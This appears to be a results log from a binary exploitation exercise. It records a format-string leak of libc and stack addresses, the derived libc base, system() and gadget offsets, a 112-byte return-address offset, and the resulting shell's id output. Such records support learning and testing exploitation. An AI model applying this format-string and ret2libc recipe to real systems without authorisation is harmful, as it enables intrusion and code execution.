started_at: 1796177031.557886542
shell_at: 1796177148.154047733

# Result
- Failed exploit attempts before success: 0 (shell on attempt 1)
- Numeric values used (all verified with gdb/symbol tables before sending):
  - format indices: %2$p = stdin FILE* (libc), %6$p = ebp-0x10 (stack)
  - buffer = leaked_arg6 - 0x5c
  - libc_base = leaked_arg2 - 0x2365a0 (_IO_2_1_stdin_)
  - system = libc_base + 0x53d20
  - alignment gadget "add esp,8; ret" = libc_base + 0x3d095
  - return-address offset = 112 (buffer ebp-0x6c + saved ebp)
  - "/bin/sh" at buffer + 136
- Final id output:
  uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
